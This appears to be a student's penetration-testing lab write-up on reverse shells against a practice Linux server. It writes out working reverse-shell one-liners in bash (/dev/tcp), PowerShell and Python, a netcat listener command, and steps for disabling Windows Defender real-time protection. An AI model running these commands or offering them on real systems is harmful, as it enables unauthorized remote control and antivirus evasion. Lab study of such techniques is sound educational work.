# Reverse Shells


A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.

In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited systems

## Deliverable 5
We can create a reverse shell on kali by running this command (on the listener machine): nc -nlvp PORT
We can then type this on a target machine: /bin/bash -i >& /dev/tcp/IP_OF_LISTENER/PORT
However, this type of connection is not encrypted and it is shown in cleartext in Wireshark.

We can create a reverse shell on a target machine: powershell -c "$client = New-Object System.Net.Sockets.TCPClient("IP_OF_LISTENER",PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
The listener command is the same as one above.

We can also create a reverse shell in python: "python -c 'import socket,subprocess;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("IP", PORT));subprocess.call(["/bin/sh","-i"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'"

We can turn off Windows defender by selecting the "Windows Security" app from the Start menu. Then we go to Virus & threat protection, and under Virus & threat protection settings we select Manage settings. Now we can switch the Real-time protection to Off.

I would really like to dive deeper into the PowerShell reverse shell code and find out how it works under the hood.

Sources: https://support.microsoft.com/en-us/windows/turn-off-defender-antivirus-protection-in-windows-security-99e6004f-c54c-8509-773c-a4d776b77960 
https://book.hacktricks.xyz/shells/shells/windows 
https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#python